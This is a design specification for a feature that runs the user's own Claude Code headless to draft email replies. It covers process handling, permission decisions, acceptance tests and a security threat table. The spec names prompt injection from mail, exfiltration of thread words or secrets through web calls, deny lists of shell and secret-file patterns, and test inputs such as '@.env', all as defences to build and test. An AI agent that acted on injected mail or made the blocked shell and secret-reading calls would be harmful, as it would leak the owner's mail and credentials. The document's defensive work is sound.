  Open questions, Sources, On the web and Refused, all plain text with R-19, key and path marks. **[23 Dec]** Sources are the
  agent's words; On the web is what HyperMe saw leave, apart, so one cannot pass for the other. Characters the user could not see
  are taken out of the reply and the lists, and so are spaces at the end of a line or repeated between words, and all but one of several empty lines, since a file could
  leave in a saved draft that way; an emoji joined from several shows as its parts.
- **R-33.** An invalid or missing object shows "The agent did not return a draft" with Retry and
  creates nothing.
- **R-44 [22 Dec].** The agent may answer that the mail needs no reply, as a quick draft may (#654); the
  panel then shows today's no-reply state with the agent's reason. Nothing is created. **[23 Dec, slice 6]** The reason is marked as
  the agent's ("Claude Code says: …"), since a mail may have written it, and what left for the web or was refused is listed under it, as on a
  draft. A body that would not do is a missing draft (R-33), never "no reply needed".
- **R-45 [22 Dec].** A run is the app's one Draft while it lives: another Draft asked for meanwhile
  brings the running line back instead. A dictation or a command's card parks the running line as it
  parks a Draft; the run goes on. The quick draft the run started from is kept: a run that is stopped,
  fails or needs no reply gives it back as it was. **[23 Dec, the owner's answer O-13]** After Stop it comes back at once, with
  the line "Deep task stopped. Nothing was saved."; after a failure or "no reply needed", a card says why first, and closing that card
  brings it back. **Defaults he may veto:** it also comes back when he closes the start card, or one that says why nothing can start. It
  comes back as any parked Draft does: its buttons work and it holds no keys, so a second Esc cannot drop it. So does the running
  line after a dictation: its Stop button works, and an Esc meant for another app does not stop the run.
  **[23 Dec, slice 6]** A card of a deep task that leaves by itself, or that another card replaces, leaves the quick draft parked, never
  lost; after a failure or "no reply needed" the draft then carries the reason in a line, since the card may have gone unread. A dictation
  that is running when the start card is due ends that start: a card then says that it did not start, and closing it gives the quick draft back. Cards that
  rise on their own wait while the run's line is on screen, as they do for a parked Draft. **[25 Dec, default he may veto]** So, as for a parked
  Draft, a meeting's time to join passes it once it was left alone for two minutes (spec 1291 R-6), and it is back after it: the run goes on, and a
  question keeps what was typed. With drafts turned off (R-46) nothing comes back.
  While HyperMe looks at Claude Code for the start card, or again after Retry, the quick draft counts as the one open Draft too. The line
  with the reason is read whole: it wraps, and the key hints go below it (amends spec 577, answer 9, "one line").
- **R-46 [22 Dec].** Turning email drafts off, or removing the account, during a run stops it as Esc does
  (as #639 for a quick draft).
- **R-34.** Enter on the Draft card saves the Gmail draft through spec 381's existing path, and
  nothing else in this spec creates, sends or posts anything.

### Life of the process

- **R-35.** The agent runs in its own process group; standard input stays open for the run;
  standard error is drained, mapped to a failure kind and dropped, never logged.
- **R-36.** A keep-awake guard (`IOPMAssertion`) is held while a run lives and released however it
  ends. Not signed in, plan limit, budget or turns used up, and the time limit each show their own
  line (research section 6) and create nothing.

### Privacy and logs

- **R-37.** No material, result text, question, option, typed answer, tool argument or tool output
  reaches the command log, traces or log files. Traces keep counts and times only.
- **R-38.** Terms (research section 7): every run started by the user, for one task; one at a time;
  HyperMe never reads, copies or forwards the agent's credentials (`claude auth status --json`
  reads the sign-in kind only); the copy says "runs in your Claude Code" and never presents HyperMe
  as Claude Code.
- **R-39.** With `keep_thread = true` (DD-5, the owner's answer), the run's transcript stays in
  Claude Code's own history on the Mac; the owner is told before the day how to delete it.

### The decision

- **R-40.** The decision rule, written before the day and agreed by the owner: at least 8 runs that
  reached a result. Deep runs go into 0.4 as the research's slices say if, of those, at least half
  were sent after few edits **and** in at least half a quick draft would not have done. Stopped and
  failed runs are counted apart and do not lower the bar. The question card stays in 0.4 if at
  least one answered question made a draft better. Allowing unknown tools with the A key stays in
  0.4 if at least one allowed call made a draft better and the owner regrets no allowed call.

### Budgets

- **R-41.** With `deep_runs` on and no run, idle memory and CPU are unchanged within noise (1 MB):
  no job, thread, timer or process of this spec lives between runs.
- **R-42.** Each slice's pull request reports the change in the app's binary size.

### After a crash

- **R-43.** When a run starts, HyperMe records its process group id in the app's data; when the
  run ends, it removes it. At the next launch, a recorded group still alive
  is ended (stop, then kill after 2 s) and the record removed. **[22 Dec]** The record holds the start time too, so a
  reused number is never mistaken for a run. **[23 Dec]** Number and start time are the whole test: a program may start
  another in its own place, so its path says nothing. If only the MCP servers are left, they are not touched: a server
  over standard input is meant to end when its input closes. The contract check proves it for a fake one; we cannot
  promise it for every server of the user's. **[23 Dec, slice 6]** When a run is asked to end, its processes are written down too, each with its
  start time. If one of them is still in the group at quit or at the next launch, the group is ended, also with its leader gone. **[23 Dec]** Quitting HyperMe ends the run as well: the real program was still
  running 20 s after its input and output were closed, so it does not end by itself. **Known gap:** a server left alone by a run that nobody stopped (HyperMe
  crashed, then Claude Code ended by itself) is not touched.

## 4. Acceptance criteria

All automatic ones but AC-58 and AC-67's second half (the contract check, run by hand on the real program
against a stand-in model) use a fake agent binary (it records its arguments, environment and standard
input, and plays scripted stream lines and asks) and the fake MCP server; no real agent, no key,
no paid call. Each proves one behaviour. **S** marks a security refusal test (section 6).

Switch and start:

- **AC-1.** With `deep_runs` off, no Deep task key or button shows and nothing is spawned. (R-1)
- **AC-2.** Withdrawn on 22 December 2026: the 0.3 switch no longer exists.
- **AC-3.** Esc on the start card spawns nothing. (R-4, R-5)
- **AC-4.** A second deep task while a run lives says so and spawns nothing. (R-6)

Input and command line:

- **AC-5 (S).** The fake agent's arguments hold no mail text, subject, address, user's words,
  style or display name. (R-7)
- **AC-6.** Its standard input holds the thread in `mail::wrap`'s fence, then the words, style and
  name. (R-7)
- **AC-7 (S).** No variable ending in `_KEY`, `_TOKEN` or `_SECRET` reaches the fake agent, and
  `PATH` is the fixed list, and R-10's two switches are set. (R-10)
- **AC-8.** The binary is found from the config path or the known folders with no shell `PATH`;
  in none, the start card says how to install it and nothing is spawned. (R-11)
- **AC-9 (S) [22 Dec].** With no record, or one whose version, path, size, date or
  fingerprint differs, the start card says "not checked yet" and Enter starts nothing. (R-12)
- **AC-10.** The fixed flags of R-9 are present. (R-9)
- **AC-11.** `--no-session-persistence` is passed exactly when `keep_thread` is false. (R-9)
- **AC-12 (S).** The deny list holds Bash, the secret-file reads for each folder, the presets'
  forbidden, off, ask and `plan_only` tools, the R-16 patterns under user and `mcp__claude_ai_`
  names, and the shell, terminal, browser and code-running patterns. (R-15, R-16)
- **AC-13 [22 Dec].** `decide` allows the presets' read tools on their mapped server when what they carry passes R-14c. It never allows
  by itself a call of any other server's tool, whatever it is given: it refuses what R-14d, R-17, R-17a and R-25 refuse, and asks for the rest (R-17b).
  It allows nothing the deny list matches, and the command line holds no `--allowedTools`. (R-9, R-14)
- **AC-14.** `--disallowedTools` is built from `decide`'s table: for every row, the argument and
  `decide` agree. (R-13)
- **AC-54 (S) [22 Dec].** The fake agent calls each tool of R-9 and an MCP tool: each not already refused by
  Claude Code reaches `decide` before its result, and each reply holds an explicit `allow`, `deny` or `ask`; when `decide`'s input
  cannot be read, the reply is a protocol error. (R-13a)
- **AC-55 (S) [22 Dec].** A result that is not an error for a call never allowed ends the run. (R-13b)
- **AC-56 (S) [22 Dec].** Each wrong start of R-12a's first step ends the run and the fake agent's input holds
  no material; each of the second (a server with another `source`, or none, among them) ends it with
  no call answered, and the words say the mail was given.
  (R-12a)
- **AC-57 (S) [22 Dec].** `--mcp-config` names the configured paths, and a run works when HyperMe has no
  right to read that file. (R-9a)
- **AC-58 (S) [22 Dec].** The contract check passes on the installed Claude Code, and writes no record
  when any one row fails (shown with a fake agent that breaks each row in turn). (R-12)

`decide`, one row each (a table test):

- **AC-15 (S).** A call `decide` refuses for each reason of R-17 and R-25: each write verb of R-16;
  `Bash`; each shell, terminal, browser and code-running pattern; a read of each secret-file
  pattern; a path outside the folders; a `plan_only` tool. **[22 Dec]** Among them `sendmail`,
  `resend_email`, `unlabel_thread`, `unassign_issue`, `createissue`, and `mark_thread_spam` on an unmapped server;
  and on a mapped Linear server `resolve_diff_thread`, and a tool no list
  names, which is refused and not asked.
- **AC-16.** A tool on the read list is allowed without an ask.
- **AC-17.** An unknown tool with no refusal reason that declared itself read-only is an ask (R-70).

Asks:

- **AC-18 (S).** Every scripted ask gets exactly one answer, in each of: a key, Esc, the timeout,
  Esc on the running line, the queue dropped, the process exiting with asks open. (R-22)
- **AC-19 (S).** A malformed ask, an unknown subtype and an MCP elicitation are each refused and
  counted. (R-22)
- **AC-20.** A question with one option set: a digit sends that option's label. (R-23)
- **AC-21.** A request with three questions shows them one after another and sends all three
  answers together. (R-23)
- **AC-22.** A question that allows several choices takes several digits. (R-23)
- **AC-23.** A question with no options takes typed text only. (R-23)
- **AC-24.** A typed answer is sent as typed, with nothing added. (R-23)
- **AC-25.** A permission ask for an unknown tool shows server, tool and
  full arguments and the line "**own** says this tool only reads. HyperMe can't check that". (R-24, R-71)
- **AC-26 (S).** On that card, Enter refuses the call. (R-24)
- **AC-27.** On that card, A allows that one call; the same tool asks again on its next call.
  (R-24, R-18)
- **AC-28 (S).** When the arguments are cut, A does nothing until ⌘K has shown them in full; and it
  never does before their end has been in view. (R-24, R-31a)
- **AC-29 (S).** When an argument holds 20 or more characters of the thread, the card says "This
  sends words from the mail" and A is not offered. (R-24)
- **AC-30 (S).** No answer HyperMe sends carries a permission update; Claude Code's settings files
  in the fake home are unchanged after a run. (R-18)
- **AC-31.** Every card carries the header and the "may have shaped this" line. (R-26)
- **AC-32.** The card's text is plain text with R-19, key and path marks, and no live link. (R-26)
- **AC-33 (S).** A key pressed within 500 ms of the card appearing, or of the last key, does nothing. (R-27,
  R-27a)
- **AC-34 (S).** Keys typed while another app or the sheet holds the keyboard never answer the
  card. (R-27)
- **AC-35.** Two asks show one after another, in order. (R-28)
- **AC-36 (S).** The sixth ask of a run is refused without a card, and the running line says why.
  (R-29)
- **AC-37.** The time limit pauses while a card is open and resumes when it closes. (R-30)
- **AC-38 (S).** The hard limit ends a run that keeps cards open. (R-30)
- **AC-39.** A card left 10 minutes is answered as Esc. (R-31)

Result:

- **AC-40.** A valid object lands in the Draft card with the header, the app's recipients,
  subject and thread, and Sources, Open questions and Refused under ⌘K. (R-32, R-8)
- **AC-41.** An object failing the schema shows "The agent did not return a draft" with Retry and
  creates nothing. (R-33)
- **AC-42.** A body failing `draft::checked` does the same. (R-33)
- **AC-43 (S).** Nothing reaches the fake Gmail server's `create_draft` during or after a run until
  Enter on the Draft card; after Enter, exactly one call. (R-34)
- **AC-44.** Each web query and fetched address in the stream shows on the running line as it
  arrives and is listed under On the web **[23 Dec]**. (R-19, R-32)
- **AC-45.** Each refusal shows on the running line and under Refused, with tool and arguments.
  (R-19)

Process, failures, logs:

- **AC-46.** Esc on the running line ends the process group (stop, then kill after 2 s):
  "Deep task stopped. Nothing was saved." (R-20, R-45) **[23 Dec]** Quitting or restarting HyperMe during a run ends it too. (R-43)
- **AC-47.** The time limit does the same, and says "Stopped at its time limit. Nothing was saved.": 10 minutes, or 20 with questions. (R-20, R-36)
- **AC-48.** The keep-awake guard is released when a run ends done, stopped or failed. (R-36)
- **AC-49.** Not signed in, plan limit, and budget or turns used up each show their own line from
  the result's subtype or **[23 Dec]** the kind of error Claude Code gives with it (`authentication_failed`, `rate_limit`,
  `billing_error`), never from its words, and create nothing. (R-36)
- **AC-50a (S).** A clean WebSearch or WebFetch is allowed without a card; one whose query or
  address carries 20 or more characters of the thread is refused and shown under Refused. (R-14a)
- **AC-50b (S).** A WebFetch whose address carries a secret-scan pattern is refused. (R-14a) **[23 Dec]** So is a call to the web or a server that holds a character
  no one sees, and a web call the card would not show whole. (R-14d)
- **AC-50c (S).** A WebFetch whose address carries 20 or more characters of a file the run read is
  refused. (R-14a)
- **AC-76 (S) [23 Dec].** A WebFetch of a link that a web search or a fetched page returned is allowed. It is refused
  when the thread, the user's words, a file or an MCP result holds the link too, when anything is added to it or cut from it (but a `#part`), and when
  it carries a key, a contact or a private address. An MCP tool that asks for it gets none of this. (R-14a, O-10)
- **AC-67 (S) [22 Dec].** Every message HyperMe writes is marked `client_composed`. In the contract check a mail
  with `@README.md`, `@.env`, a path outside, `@fake:resource` or a leading `/context` reaches the stand-in
  model as text only. (R-7a)
- **AC-68 (S) [22 Dec].** A web call whose query or address holds 20 characters of the user's words, the style, a typed answer or a
  failed tool's output is refused; so is one while an earlier call has no result, one past the 20 MB, and **[23 Dec]** one after a PDF or a picture was
  opened. (R-14a)
- **AC-69 (S) [22 Dec].** A read-list tool that looks like the web gets the web checks; another is refused when
  it carries a key, a file's text or another server's output, and allowed with its own server's. Words of the mail
  are allowed in a preset read on a mapped server (O-6, 23 Dec), also after another server returned the same mail, and refused in every other: a
  tool that looks like the web, one with an address in its arguments. `tavily_search`, on no mapped server, shows its card, without `A` when it carries them.
  (R-14c)
- **AC-70 (S) [22 Dec].** A withdrawn ask closes its card, nothing is sent for it, and the next ask shows. (R-21a)
- **AC-71 (S) [22 Dec].** A result with content from a file with a secret name ends the run. (R-13d)
- **AC-72 (S) [22 Dec].** Every read of every preset is allowed by `decide` on a mapped server and matches no
  deny pattern of the command line; on an unmapped one it is unknown or refused. (R-14, R-17a)
- **AC-73 [22 Dec].** Another Draft asked for during a run brings the running line back and starts nothing. (R-45)
- **AC-74 (S) [22 Dec].** One web call seen by both routes shows once and counts once; a permission request with
  no decision before it, or another input, is refused. (R-13a)
- **AC-75 (S) [22 Dec].** With another app in front, an `a` and a digit typed there reach that app and answer
  nothing; after a click on the card, `A` allows the call. A second permission card that takes its place
  is not answered by `A` until it is clicked too. (R-27a)
- **AC-59 (S) [22 Dec].** A web call holding an email address or a phone number of the thread is refused;
  so is each address form of R-14b. (R-14b)
- **AC-60 [22 Dec].** A line of an unknown type is skipped and the run ends normally; a line that is not
  JSON ends the run. (R-21a)
- **AC-61 [22 Dec].** A no-reply answer shows the no-reply state and creates nothing. (R-44)
- **AC-62 [22 Dec].** After Esc, a failure or a no-reply, the quick draft is back with its text **[23 Dec]**: at once after Esc,
  after the card that says why in the others. (R-45)
- **AC-63 [22 Dec].** A dictation during a run leaves the run alive and the running line comes back. (R-45)
- **AC-64 (S) [22 Dec].** Drafts turned off during a run end the agent's process group. (R-46)
- **AC-66 (S) [22 Dec].** A run whose adapter lacks a guard its policy needs is refused before anything is
  spawned. (Section 7)
- **AC-65 [22 Dec].** With three projects, the start card lists them with the first chosen; 2 then Enter
  runs in the second one's folder. (R-4a)
- **AC-50d (S).** A Read, Grep or Glob of a symbolic link inside a folder that points outside the
  folders, and of one that points at a secret file, is refused by `decide`. (R-17)
- **AC-50e.** Each new secret pattern of R-15 and a project's `secret_patterns` are in the deny
  list. (R-15)
- **AC-50f.** A recorded process group still alive at launch, led by the process that was recorded (number and start time), is
  ended and the record removed; a record whose group is gone is only removed; a group led by
  another process is left alone. **[23 Dec]** A group whose leader is gone is ended when a process written down as the run was
  stopped is still in it. (R-43)
- **AC-50 (S).** No marker word from the material, the result, a question, a typed answer, a tool
  argument or a tool output reaches the command log, traces or log files (slice 6's marker-word
  test over a full run with asks). (R-37, R-35)

Manual:

- **AC-51a** *(manual, each slice)*. Idle memory and CPU with `deep_runs` on and no run, against
  off, within 1 MB and near 0%; the binary size change in the pull request. (R-41, R-42)
- **AC-51.** Section 8's rows recorded in `docs/results/`, and the gate met.
- **AC-52.** Part B0 recorded (counts only) and the owner's go.
- **AC-53.** The day's records in `docs/results/` and R-40 applied.

## 5. Prior art and reuse

### How the agents are driven headless today (official docs, checked 6 December 2026)

Claude Code 2.1.332 (`claude --help`) and code.claude.com/docs (headless, CLI reference,
permissions, security, Agent SDK pages):

- Confirmed: `-p`; `--restricted` (removes code-running tools and WebFetch unless `--tools` names
  it, ignores user, project and local settings but not managed settings, confines file tools to the
  working folders, refuses `bypassPermissions`; user MCP servers still start unless
  `--strict-mcp-config`); stream-json in and out (`--verbose` for output); `--json-schema` with
  `structured_output` absent when invalid; `--tools` does not affect MCP tools; deny before ask
  before allow; deny globs in MCP names (`mcp__*`), allow globs only after a literal server;
  `--max-budget-usd` ("spend can pass the cap"), `--max-turns`, `--no-session-persistence`;
  `--resume`, `--desktop --resume`; result fields `total_cost_usd`, `num_turns`, `session_id`,
  the five subtypes, `permission_denials`; `claude auth status --json` with `authMethod`.
- Changed: `manual` is an alias of `default`, and `-p` starts in it since 2.1.302;
  `--permission-prompts host|none`, where `none` removes AskUserQuestion and refuses all prompts;
  the macOS default tool set leaves out Grep and Glob.
- The documented way to answer asks is a host callback: the Agent SDK's `canUseTool` (TypeScript,
  Python) or `--permission-prompt-tool mcp__<server>__<tool>`. The stdio `control_request` and
  `control_response` messages are not documented as a CLI contract of their own; the next part shows
  they are what the SDK's `canUseTool` runs on.
- Not passed in permission requests: a tool's `readOnlyHint` or `destructiveHint`. So `decide`
  never relies on them.
- `--bare` reads only an API key and will become the default for `-p` in a future release: a
  watch item for plan logins.
- Security page: "avoid piping untrusted content directly to Claude"; "no system is completely
  immune". Deep runs do so on purpose, with the owner's approval (DD-2, DD-3).
- Terms (legal and compliance page): third parties may not "route requests through" consumer plan
  credentials on behalf of users, nor "collect, store, or intermediate" them; an end user may sign
  in to "the unmodified Claude Code binary" with his own plan. Starting the user's own installed
  binary on his own login, with no token handling, reads as fitting the last; not an explicit
  statement (R-38). The Agent SDK with a plan token would not fit, so the trial never uses it.

Codex CLI (docs now at learn.chatgpt.com; not installed on the Mac; out of the trial): `exec` runs
read-only by default; `--ask-for-approval` is now `on-request` or `never`; MCP servers run outside
the sandbox and may be cancelled under read-only with `never` (a user report, unconfirmed);
`enabled_tools` and `disabled_tools` per server; `default_tools_approval_mode` with `writes`; live
approvals only through the experimental `app-server`. A Codex spike comes before 0.4 decides its
adapter.

### Checked again on 22 December 2026

Read that day at `code.claude.com/docs/en/…` (page named in brackets), and Claude Code 2.1.352 run here;
the newest was 2.1.355. Where this differs from the 6 December list above, this holds.

- **Hooks from the host program** [agent-sdk/hooks, hooks]: a `PreToolUse` callback registered in
  `initialize` sees every call not already denied by name or path; `onFailure: "block"` blocks when it fails or
  times out. Then come deny rules, ask rules, mode, allow rules, then the permission request. A hook's `allow` overrides neither a
  deny nor an ask rule (P-4). The permission request alone never sees reads inside the working folders
  [agent-sdk/permissions], and waits until it is answered [agent-sdk/user-input].
- **WebFetch** [tools-reference, permissions]: no prompt for "a built-in set of preapproved documentation
  domains"; an ask rule brings the prompt back. A redirect to another host is not followed.
- **Read denies for Grep and Glob are "best-effort"** [permissions]. They held in every probe.
- **Mods** [plugins/mods] are new: plugins whose code runs inside Claude Code and may answer for a tool
  call. `--restricted` did not load a user's plugin (P-6), `disableAllHooks` stops their hooks, R-12a
  refuses any that is not built in.
- **macOS permissions [24 Dec, tested].** A program an app starts gets the app's microphone and Accessibility permissions, and so
  does what that program starts. One that is let go at its start gets neither ([result](../../docs/results/2026-12-24-child-permissions.md)). Hence:
- **R-72 (accepted 24 December).** On macOS, HyperMe starts the agent **let go**: macOS then holds the agent, not HyperMe, to answer for itself and for
  what it starts. The runner starts it held, so nothing of it has run, and asks macOS who answers for it. Only when the answer is the agent itself
  is it written down (R-43), let run and given the task. If either call is missing, one fails, or the answer is anything else, it is ended without
  having run, and the card says: "Deep tasks can't start safely on this version of macOS, so nothing was started." There is no setting to go on
  without. Every start of the agent's program goes this way, the question for its version and, later, for its sign-in included. It gets the run's
  own environment and nothing of HyperMe's (R-10). The answer says who is asked, not what macOS then allows: that is what AC-88 checks, on the
  macOS the hosted Macs have. A new major version is checked only once the job's image is changed to it, so users may have it first.
  The call is `responsibility_spawnattrs_setdisclaim`, which Apple does not document; Chromium, Firefox and LLDB use it. Should Apple take it away, the
  way left is a launchd job, which was not tested and needs a file per run and other means to pass the pipes and stop the group.
- **AC-87 (S, slice 4).** The runner's own start gives a program that answers for itself, and so does what that program starts, with its pipes, group,
  folder, environment and exit as before; a program started the ordinary way in the same test does not. With the call missing, failing or without
  effect, nothing of the program runs and the run says so. (R-72)
- **AC-88 (hosted Mac, slice 4; and every night).** The real runner, inside a bundle that holds the microphone and Accessibility permissions, starts an
  agent that starts a server: neither has either permission, while the same two started the ordinary way have both, so the check can fail. No answer
  from a checker counts as a failure, never as "no permission". The agent's file is named by a version number, as an installed one may be. The same
  run records what the user would see: whether macOS asks for the microphone, in whose name, with a picture; and whether an agent
  that was let go can read a project in Documents and on the Desktop, or macOS asks first. No window of macOS is closed or answered: one
  that stood over a case's test window makes that case "not measured", which is red, and the summary names it. Only the agent let go of really
  tries the microphone, last of all, and macOS's question must be in that program's own name, or a refusal; for the server it starts macOS is
  only asked, since a standing question holds back every other program's microphone. (R-72)
- **Its design's review (24 December 2026).** One short architect pass in a clean context: FIX FIRST, the decision not reopened. All taken: the
  program is held before it is asked about, its environment is the run's, one start for every use, a cut argument is an error, the check's record
  covers the new file, and the two criteria above. Open: an unanswered question of macOS can hold an agent until the time limit, and the card must
  not call that the agent's failure (slice 6); whether the keychain sign-in is unaffected is seen in the first real run.
- **`--bare`** "will become the default for `-p` in a future release" [headless] still stands, and reads only
  an API key.
- **Sign-in on this Mac:** `claude auth status --json` says `loggedIn: false`. The desktop app's login is
  not the command line's, so the owner signs in once before B0 (section 9).
- **Terms** [legal-and-compliance]. As on 6 December: no routing "through Free, Pro, Max, or Ultra plan
  credentials on behalf of their users", no collecting or storing tokens; and nothing prevents "an end
  user from signing in to the unmodified Claude Code binary with their own Claude subscription". **New to
  us:** a section "Can customers offer Claude Code in their products?" says that "preinstalling or running
  Claude Code in your products or services" requires Anthropic's Commercial Terms, an unmodified binary
  with every sign-in method kept, and each user paying with their own account. HyperMe preinstalls nothing
  and starts what the user installed; whether that is "running Claude Code in your product" the page does
  not say. The trial, on the owner's Mac with his own login, stays as he acknowledged. **Before 0.4 gives
  deep runs to other people it needs an answer from Anthropic** (section 12, O-5).

**Codex** (learn.chatgpt.com/docs and `openai/codex` at `rust-v0.179.0`, read that day; not installed, not
run). What 0.4's adapter meets:

- `codex exec`: read-only sandbox by default, `--json`, `--output-schema <file>`, `--ephemeral`,
  `--ignore-user-config`. It asks nothing; the policy must be given before the start (`enabled_tools`,
  `disabled_tools` per server, `web_search`).
- `codex app-server` over standard input and output is JSON lines with approval requests for commands, file
  changes and permissions; its question to the user (`tool/requestUserInput`) is marked experimental.
- Hooks: `PreToolUse` sees shell and MCP calls but **not the hosted web search**, and its error, timeout or
  malformed answer "can let the tool run".
- In the read-only sandbox Codex reads files **by running commands**. That meets "no shell" of
  `CLAUDE.md` head on: the owner decides it when 0.4 comes to Codex, not now.
- Sign-in: ChatGPT plan or API key; the pages recommend an API key for "programmatic" use.

So a Codex run cannot give the same guarantees as a Claude Code one today: no check of web queries, and
hooks that fail open. Section 7 makes the adapter say so.

### Libraries looked at on 22 December 2026

| Library | What it is | Verdict |
| --- | --- | --- |
| `process-wrap` 11.1.0 (MIT or Apache-2.0, 22 million recent downloads, released 9 December) | Process groups on Unix and Job Objects on Windows for tokio | **Left for now.** tokio's own `process_group(0)` and `libc::killpg`, both in the tree, are a few lines on macOS and Linux. Take it when Windows comes: that is where the hard part is |
| `claude-codes` 2.1.355 (Apache-2.0, one author, 37,000 recent downloads) | Rust types for the stream, released with each Claude Code | Left. We read about eight message kinds, must refuse what we do not know, and would tie our release to a one-person crate's daily one |
| `claude-agent-sdk-rs`, `cc-sdk`, `claude-code-sdk` (MIT) | Community ports of the Agent SDK | Left: small, months behind, and the owner ruled the SDK out (Q-2) |
| `agent-client-protocol` 5.9.0 (Apache-2.0, 3.5 million recent downloads) | The protocol editors use to drive many agents | Left for the trial: Claude Code speaks it only through an adapter built on the Agent SDK. Worth a second look for 0.5, when more agents than two are in play |
| `keepawake` 0.6.1 (MIT) | Keep-awake on three systems | Left: one call in `objc2-io-kit`, whose feature is already on. Look again for Windows and Linux |
| Anthropic's Python Agent SDK (MIT), vibe-kanban (Apache-2.0) | How the control protocol is spoken | **Read as the reference** for the messages; anything copied goes to `NOTICE.md` |

### How open-source projects wrap Claude Code headless (checked 6 December 2026)

Read with `gh` and the projects' source; stars as GitHub showed them that day. Only MIT, Apache-2.0
and BSD code may be borrowed (recorded in `NOTICE.md` if it is); the rest was read for ideas only.

| Project | Licence | How it starts Claude Code | How asks reach it |
| --- | --- | --- | --- |
| Anthropic's Agent SDK for Python (`anthropics/claude-agent-sdk-python`, about 8.7k stars) | MIT | spawns `claude` with stream-json in and out | `canUseTool` is implemented as `--permission-prompt-tool stdio` plus the control protocol: `_configure_can_use_tool` in `types.py` sets `permission_prompt_tool_name="stdio"` "so the CLI sends permission requests over the control protocol"; requests carry a `request_id`, answers `allow` (with `updatedInput`) or `deny` (with a message); AskUserQuestion comes through the same callback |
| Anthropic's Agent SDK for TypeScript | no licence shown | the same, by its docs | the same (read for ideas only) |
| vibe-kanban (`BloopAI/vibe-kanban`, about 29k stars, Rust) | Apache-2.0 | subprocess, stream-json, `--permission-prompt-tool=stdio` | the control protocol in Rust (`crates/executors/src/executors/claude/protocol.rs`, `client.rs`): `can_use_tool` to an approval or, for AskUserQuestion, a question with a timed-out state; a `PreToolUse` hook returning "ask" sends every call to it; cancel by an `interrupt` request |
| claude-agent-acp (formerly Zed's Claude Code adapter, about 2.8k stars) | Apache-2.0 | through the TypeScript SDK | `canUseTool` mapped to the Agent Client Protocol's permission request; AskUserQuestion parsed from it |
| Crystal (`stravu/crystal`, about 3.1k stars, last change February 2026) | MIT | subprocess, `--mcp-config` and `--permission-prompt-tool mcp__crystal-permissions__approve_permission` | route (a): a small stdio MCP server per session forwards each ask to the app over a Unix socket; whether AskUserQuestion reaches such a tool is not shown |
| opcode (about 22.5k stars, Tauri) | AGPL-3.0 (ideas only) | `claude -p` with permissions skipped | no permission handling at all |
| claudecodeui, claude-squad | AGPL-3.0 (ideas only) | the SDK; tmux | not inspected further |

**What it shows.** Route (b) is the established pattern: it is what Anthropic's own SDKs run on,
and what the largest Rust wrapper uses in production, so a change to it would break Anthropic's
SDKs too. Route (a) is a documented flag but the less common pattern, needs an extra process and a
socket, and may not carry questions at all, so it could end up needing (b) anyway. Hence the
owner's choice in Q-2 of (b), with the guards of section 7 (golden fixtures, the contract check,
failing closed). vibe-kanban's handling of a missing `tool_use_id` (allowed with a warning) is not
followed: HyperMe refuses such an ask (R-22).

### What our code reuses

| Need | Reused | New |
| --- | --- | --- |
| The card and its keys | the card in the pill panel (`Card.svelte`, `DraftPanel.svelte`, card keys, `pill.rs`, `KEY_HOLDER`; #561 has landed), its Edit form's way of taking the keyboard for a typed answer | a `pill::Card` variant for asks, fed by a core ask queue (0.4's Chat can show the same asks) |
| Asks as approvals | spec 166: `ApprovalAsk`, `Choice`, `Approval::NoAnswer`, `spans` for safe text, `OpenCards` and `approval::within` for the paused limit; `approvals::Pending` (one at a time, timeout, cancel all, id matching) were looked at and stay where they are: slice 2's `deep::run` has its own queue | a typed-text answer for questions |
| Never-for-the-agent tools | #390's `plan_only` mark and the presets' `forbidden_tools`, `ToolLists`, `registry::glob` | the write verbs and shell, terminal and browser patterns |
| The thread read and recipients | `draft::prepare`'s read half, extracted as `read_for_reply` and shared | the extraction |
| Mail as data | `mail::wrap` (R-25) | none |
| The result | the Draft card (`mail_draft.rs`, R-18), `draft::checked`, `draft::arguments`, `draft::marks` | header; Sources, Open questions, Refused; key and path marks |
| JSON checks | `jsonschema` in `hyperme-core` | the draft schema |
| Process and keep-awake | `tokio::process` (its `process` feature), `libc` (`killpg`, already in the tree), `objc2-io-kit` (`pwr_mgt` already on) | the spawner and the guard |
| A stand-in agent and model | `crates/hyperme-standin` (its loopback server, `Record` and `Script`), `scripts/rig-e2e-lib.sh` | a fake agent program, and a stand-in for the model's API |
| One Draft at a time, parking, drafts off | `DraftWrites`, `draft_asked`, `WhileAllowed` | none |
| Logs | slice 6's marker-word test | the same over stream events and asks |

**[22 Dec]** One new crate comes with tokio's `process` feature, `signal-hook-registry` (MIT or Apache-2.0), and
`libc` becomes a direct dependency of `hyperme-platform`. Not the provider layer (R-3, spec 560).

## 6. Security

**The costly failure:** an outside agent, with the owner's folders and accounts, made to write
something, run something, read a secret, or carry mail or a secret out, by the mail it was given.

### Threats and what stops each

| Threat | Stopped by | Proved by |
| --- | --- | --- |
| A write gets through (send, draft, label, ticket, database) | the deny list (Claude Code refuses before asking), `decide` on **every call** (R-13a), no stored permission read (`--restricted`), Allow never offered for a write, no permission updates | AC-12, AC-15, AC-30, AC-36, AC-54, AC-55, A-2, A-3, A-16 |
| A shell or code-running call | `--restricted`, Bash not in `--tools` and denied by name, shell, terminal, exec and browser patterns | AC-12, AC-15, A-6 |
| A secret file read | the secret denies for each folder, `--restricted` confinement, paths outside the folders refused | AC-12, AC-15, A-4, A-11 |
| Prompt injection from the mail | the fence and the task text; questions and asks marked "may have shaped this"; the 500 ms key guard; Enter never allows; words from the mail block Allow; the ask cap and hard limit | AC-24 to AC-29, AC-33 to AC-38, A-11 |
| The result leaving the app without Enter | the agent has no write; the draft only lands on the card; only Enter calls `create_draft` | AC-43, AC-41, AC-42 |
| Mail, secrets or answers in logs | R-37, standard error dropped | AC-50 |
| HyperMe's keys reaching the agent | cleared environment | AC-7 |
| Exfiltration through the web (accepted by the owner) | every web call answered by `decide`, documentation sites included: thread words, addresses, secrets and read text refused, but for a whole link the web itself returned (O-10); each shown live; the stop-the-day rule; listed under On the web | AC-44, AC-50a to AC-50c, AC-59, AC-76, A-11, A-19, section 9 |
| A web address that acts on this Mac or its network | only `https` to public names (R-14b) | AC-59 |
| A new Claude Code that behaves differently | the contract check, then the check of each start (R-12, R-12a) | AC-9, AC-56, AC-58 |
| The user's own hooks, plugins or mods answering for HyperMe | `--restricted`, `disableAllHooks`, R-12a | AC-56, P-6 |
| A symbolic link out of the folders or to a secret | links resolved before `decide`; Part A check in the gate | AC-50d, A-18 |
| A process left running after a crash | group recorded and ended at the next launch | AC-50f |

### What cannot be enforced with today's Claude Code

Said plainly, because each stays true after everything above is built:

1. **An MCP server is a program of the user's, with his rights, started with the run.** HyperMe decides which
